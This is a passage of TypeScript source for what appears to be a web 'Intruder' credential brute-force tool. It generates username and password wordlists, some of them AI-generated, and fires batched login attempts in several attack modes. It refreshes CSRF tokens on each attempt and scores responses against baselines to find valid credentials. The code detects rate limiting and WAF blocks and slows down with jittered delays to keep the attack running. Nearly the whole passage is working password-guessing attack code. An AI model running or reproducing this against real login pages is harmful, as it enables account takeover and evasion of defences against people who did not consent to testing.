        }

        // Use detected or provided fields
        const actualUserField = usernameField || formInfo?.usernameField || 'username';
        const actualPassField = passwordField || formInfo?.passwordField || 'password';
        const actualMethod = method || formInfo?.method || 'POST';
        const actualAction = formInfo?.action || resolvedTargetUrl;
        const actualCsrfField = csrfField || formInfo?.csrfField;
        let actualCsrfValue = csrfValue || formInfo?.csrfValue;
        const actualExtraFields = { ...formInfo?.extraFields, ...extraFields };

        // Determine content type
        const isJsonEndpoint = contentType === 'json' || (contentType === 'auto' && (formInfo?.isJsonEndpoint ||
            actualAction.includes('/api/') || actualAction.includes('graphql') || actualAction.includes('.json')));
        const requestContentType = isJsonEndpoint ? 'application/json' : 'application/x-www-form-urlencoded';

        // ────────────────────────────────────────
        // STEP 2: Generate wordlist(s)
        // ────────────────────────────────────────
        let wordlist = payloads && Array.isArray(payloads) && payloads.length > 0
            ? payloads
            : await generateSmartWordlist(target.hostname, username, payloadMode, aiPrompt);

        let wordlist2Items = payloads2 && Array.isArray(payloads2) && payloads2.length > 0
            ? payloads2
            : [];

        let comboListItems = comboList && Array.isArray(comboList) && comboList.length > 0
            ? comboList
            : [];

        // For cluster-bomb/pitchfork without explicit list2, auto-generate
        if (['pitchfork', 'cluster-bomb'].includes(attackMode) && wordlist2Items.length === 0) {
            wordlist2Items = await generateSmartWordlist(target.hostname, username,
                payloadMode === 'passwords' ? 'usernames' : 'passwords', aiPrompt);
        }

        // Generate attack payloads based on mode
        const attackPayloads = generateAttackPayloads(
            attackMode as AttackMode,
            payloadMode,
            wordlist,
            wordlist2Items,
            username || 'admin',
            password || 'password',
            comboListItems,
        );

        console.log(`[Intruder] Attack payloads: ${attackPayloads.length} (mode: ${attackMode})`);

        // ────────────────────────────────────────
        // STEP 3: Multi-Baseline Establishment (3 baselines)
        // ────────────────────────────────────────
        const baselineCount = 3;
        const baselineResponses: RawResponse[] = [];
        const baselineTimesArr: number[] = [];

        for (let b = 0; b < baselineCount; b++) {
            const baselinePayload = `baseline_invalid_${Date.now()}_${b}_${Math.random().toString(36).slice(2)}`;
            const baselineBody: Record<string, string> = {
                [actualUserField]: payloadMode === 'usernames' ? baselinePayload : (username || 'admin'),
                [actualPassField]: payloadMode === 'passwords' ? baselinePayload : 'invalidpassword_baseline',
                ...actualExtraFields,
            };
            if (actualCsrfField && actualCsrfValue) {
                baselineBody[actualCsrfField] = actualCsrfValue;
            }

            const bodyStr = isJsonEndpoint
                ? JSON.stringify(baselineBody)
                : new URLSearchParams(baselineBody).toString();

            const baseResp = await rawRequest(actualAction, {
                method: actualMethod,
                headers: {
                    'Content-Type': requestContentType,
                    ...customHeaders,
                },
                body: bodyStr,
                cookies: cookieJar.isEmpty() ? undefined : cookieJar.toString(),
                followRedirects: false, // DON'T follow — we want raw status
            });

            if (baseResp) {
                cookieJar.update(baseResp.setCookies);
                baselineResponses.push(baseResp);
                baselineTimesArr.push(baseResp.responseTime);
            }

            // Small delay between baselines
            if (b < baselineCount - 1) {
                await new Promise(r => setTimeout(r, 150));
            }
        }

        if (baselineResponses.length === 0) {
            return new Response(
                JSON.stringify({ error: 'All baseline requests failed — target may be unreachable' }),
                { status: 500, headers: { ...corsHeaders, 'Content-Type': 'application/json' } }
            );
        }

        // Build statistical baseline profile
        const baselineProfile: BaselineProfile = {
            statusCode: baselineResponses[0].status,
            contentLengths: baselineResponses.map(r => r.body.length),
            medianLength: computeMedian(baselineResponses.map(r => r.body.length)),
            stdDevLength: computeStdDev(baselineResponses.map(r => r.body.length)),
            bodyHashes: baselineResponses.map(r => stableBodyHash(r.body)),
            structuralHashes: [...new Set(baselineResponses.map(r => structuralHash(r.body)))],
            title: extractTitle(baselineResponses[0].body),
            authElements: detectAuthElements(baselineResponses[0].body),
            bodies: baselineResponses.map(r => r.body.substring(0, 5000)),
            redirectUrl: baselineResponses[0].location,
        };

        const avgBaselineTime = baselineTimesArr.reduce((a, b) => a + b, 0) / baselineTimesArr.length;

        console.log(`[Intruder] Baseline: status=${baselineProfile.statusCode} medianLen=${baselineProfile.medianLength} stdDev=${baselineProfile.stdDevLength.toFixed(0)} title="${baselineProfile.title}" hashes=${baselineProfile.bodyHashes.join(',')}`);

        // ────────────────────────────────────────
        // STEP 4: Attack in batches
        // ────────────────────────────────────────
        const results: IntruderResult[] = [];
        let batchSize = Math.max(1, Math.min(concurrency, 20));
        let actualDelay = Math.max(50, Math.min(delayMs, 5000));
        let adaptiveThrottleActivated = false;

        // Pre-compile regex
        let customMatchRe: RegExp | null = null;
        let customNegativeRe: RegExp | null = null;
        try { if (matchRegex) customMatchRe = new RegExp(matchRegex, 'i'); } catch { /* skip */ }
        try { if (negativeMatchRegex) customNegativeRe = new RegExp(negativeMatchRegex, 'i'); } catch { /* skip */ }

        for (let i = 0; i < attackPayloads.length; i += batchSize) {
            const batch = attackPayloads.slice(i, i + batchSize);

            const batchPromises = batch.map(async (attackPayload) => {
                try {
                    // Apply payload processing rules
                    const processedPassword = applyPayloadRules(attackPayload.password, payloadRules, payloadPrefix, payloadSuffix);
                    const processedUsername = attackPayload.username; // Username typically not processed

                    // CSRF Refresh: re-fetch login page for a fresh token
                    if (refreshCsrf && actualCsrfField) {
                        try {
                            const csrfResp = await rawRequest(targetUrl, {
                                followRedirects: true,
                                cookies: cookieJar.isEmpty() ? undefined : cookieJar.toString(),
                            });
                            if (csrfResp) {
                                cookieJar.update(csrfResp.setCookies);
                                const csrfMatch = csrfResp.body.match(new RegExp(`name=["']${actualCsrfField}["'][^>]*value=["']([^"']*)["']`, 'i'))
                                    || csrfResp.body.match(new RegExp(`value=["']([^"']*)["'][^>]*name=["']${actualCsrfField}["']`, 'i'));
                                if (csrfMatch) actualCsrfValue = csrfMatch[1];
                            }
                        } catch { /* use existing value */ }
                    }

                    const attackBody: Record<string, string> = {
                        [actualUserField]: processedUsername,
                        [actualPassField]: processedPassword,
                        ...actualExtraFields,
                    };
                    if (actualCsrfField && actualCsrfValue) {
                        attackBody[actualCsrfField] = actualCsrfValue;
                    }

                    const bodyStr = isJsonEndpoint
                        ? JSON.stringify(attackBody)
                        : new URLSearchParams(attackBody).toString();

                    const resp = await rawRequest(actualAction, {
                        method: actualMethod,
                        headers: {
                            'Content-Type': requestContentType,
                            ...customHeaders,
                        },
                        body: bodyStr,
                        cookies: cookieJar.isEmpty() ? undefined : cookieJar.toString(),
                        followRedirects: false, // Don't follow — capture raw status
                        timeoutMs: 15000,
                    });

                    if (!resp) {
                        return {
                            payload: attackPayload.rawPayload,
                            payload2: attackPayload.rawPayload2,
                            processedPayload: processedPassword,
                            statusCode: 0,
                            contentLength: 0,
                            responseTime: 0,
                            match: false,
                            confidence: 0,
                            confidenceLevel: 'NONE' as const,
                            matchReason: 'Request failed (timeout or network error)',
                            matchSignals: [],
                            responseSnippet: '',
                            isRateLimited: false,
                            isWafBlocked: false,
                        } as IntruderResult;
                    }

                    // Update cookie jar with response cookies
                    cookieJar.update(resp.setCookies);

                    // Compute confidence score
                    const matchResult = computeConfidence(
                        { status: resp.status, body: resp.body, responseTime: resp.responseTime, location: resp.location },
                        baselineProfile,
                        successIndicators,
                        failureIndicators,
                        avgBaselineTime,
                        responseTimeThreshold,
                        customMatchRe,
                        customNegativeRe,
                        grepPatterns,
                    );

                    const snippet = resp.body.substring(0, 300).replace(/\s+/g, ' ').trim();
                    const title = extractTitle(resp.body);

                    return {
                        payload: attackPayload.rawPayload,
                        payload2: attackPayload.rawPayload2,
                        processedPayload: processedPassword,
                        statusCode: resp.status,
                        contentLength: resp.body.length,
                        responseTime: resp.responseTime,
                        redirectUrl: resp.location,
                        match: matchResult.confidence >= 50,
                        confidence: matchResult.confidence,
                        confidenceLevel: matchResult.level,
                        matchReason: matchResult.signals.join(' | ') || 'Same as baseline (no divergence)',
                        matchSignals: matchResult.signals,
                        responseSnippet: snippet,
                        responseTitle: title || undefined,
                        isRateLimited: matchResult.isRateLimited,
                        isWafBlocked: matchResult.isWafBlocked,
                        wafName: matchResult.wafName || undefined,
                        grepExtracts: Object.keys(matchResult.grepExtracts).length > 0 ? matchResult.grepExtracts : undefined,
                        setCookies: resp.setCookies.length > 0 ? resp.setCookies : undefined,
                    } as IntruderResult;
                } catch (e) {
                    return {
                        payload: attackPayload.rawPayload,
                        payload2: attackPayload.rawPayload2,
                        processedPayload: attackPayload.rawPayload,
                        statusCode: 0,
                        contentLength: 0,
                        responseTime: 0,
                        match: false,
                        confidence: 0,
                        confidenceLevel: 'NONE' as const,
                        matchReason: `Request error: ${e instanceof Error ? e.message : 'unknown'}`,
                        matchSignals: [],
                        responseSnippet: '',
                        isRateLimited: false,
                        isWafBlocked: false,
                    } as IntruderResult;
                }
            });

            const batchResults = await Promise.all(batchPromises);
            results.push(...batchResults);

            // Adaptive throttling: if we get rate-limited, slow down
            if (adaptiveThrottle) {
                const rateLimitedInBatch = batchResults.filter(r => r.isRateLimited || r.isWafBlocked).length;
                if (rateLimitedInBatch > 0) {
                    adaptiveThrottleActivated = true;
                    batchSize = 1; // Drop to single-thread
                    actualDelay = Math.min(actualDelay * 2, 5000); // Double delay
                    console.log(`[Intruder] Adaptive throttle: concurrency=1, delay=${actualDelay}ms`);
                }
            }

            // Delay between batches with jitter
            if (i + batchSize < attackPayloads.length) {
                const jitter = actualDelay * 0.3 * (Math.random() * 2 - 1); // ±30%
                await new Promise(r => setTimeout(r, Math.max(50, actualDelay + jitter)));
            }
        }

        // ────────────────────────────────────────
        // STEP 5: Compile results & statistics
        // ────────────────────────────────────────
        const highConfidence = results.filter(r => r.confidenceLevel === 'HIGH');
        const mediumConfidence = results.filter(r => r.confidenceLevel === 'MEDIUM');
        const matches = results.filter(r => r.match);
        const rateLimited = results.filter(r => r.isRateLimited);
        const wafBlocked = results.filter(r => r.isWafBlocked);
        const responseTimes = results.filter(r => r.responseTime > 0).map(r => r.responseTime);
        const avgResponseTime = responseTimes.length > 0 ? responseTimes.reduce((a, b) => a + b, 0) / responseTimes.length : 0;

        console.log(`[Intruder] Complete: ${results.length} tested | HIGH: ${highConfidence.length} | MEDIUM: ${mediumConfidence.length} | Rate-limited: ${rateLimited.length} | WAF: ${wafBlocked.length}`);

        return new Response(
            JSON.stringify({
                results,
                stats: {
                    totalTested: results.length,
                    matchCount: matches.length,
                    highConfidenceCount: highConfidence.length,
                    mediumConfidenceCount: mediumConfidence.length,
                    rateLimitedCount: rateLimited.length,
                    wafBlockedCount: wafBlocked.length,
                    baseline: {
                        status: baselineProfile.statusCode,
                        contentLength: baselineProfile.medianLength,
                        contentLengthStdDev: Math.round(baselineProfile.stdDevLength),
                        bodyHash: baselineProfile.bodyHashes[0],
                        title: baselineProfile.title,
                    },
                    formDetected: !!formInfo,
                    formInfo: formInfo ? {
                        action: formInfo.action,
                        method: formInfo.method,
                        usernameField: actualUserField,
                        passwordField: actualPassField,
                        hasCsrf: !!actualCsrfField,
                    } : null,
                    wordlistSize: attackPayloads.length,
                    attackMode,
                    avgResponseTime: Math.round(avgResponseTime),
                    adaptiveThrottleActivated,
                } as IntruderStats,
            }),
            { headers: { ...corsHeaders, 'Content-Type': 'application/json' } }
        );

    } catch (error) {
        console.error('[Intruder] Error:', error);
        return new Response(
            JSON.stringify({ error: error instanceof Error ? error.message : 'Intruder attack failed' }),
            { status: 500, headers: { ...corsHeaders, 'Content-Type': 'application/json' } }
        );
    }
};